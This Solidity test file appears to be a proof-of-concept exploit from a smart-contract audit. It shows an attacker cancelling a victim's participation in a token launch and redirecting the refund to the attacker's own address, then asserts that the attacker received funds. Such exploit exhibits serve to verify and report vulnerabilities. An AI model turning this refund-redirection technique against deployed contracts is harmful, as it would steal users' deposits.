// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_378_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _victim(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupVictimParticipation();

        uint256 attackerBefore = currency.balanceOf(attacker);

        CancelParticipationRequest memory cancelReq = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory cancelSig = _signRequest(abi.encode(cancelReq));

        vm.prank(attacker);
        launch.cancelParticipation(cancelReq, cancelSig);

        uint256 attackerAfter = currency.balanceOf(attacker);
        assertGt(attackerAfter, attackerBefore, "attacker did not receive refund");

        ParticipationInfo memory info = launch.getParticipationInfo(testLaunchParticipationId);
        assertEq(info.tokenAmount, 0, "participation not canceled");
    }

    function _setupVictimParticipation() private {
        _setupLaunchGroup();
        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 amount = _getCurrencyAmount(req.launchGroupId, req.currency, req.tokenAmount);

        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();
    }
}
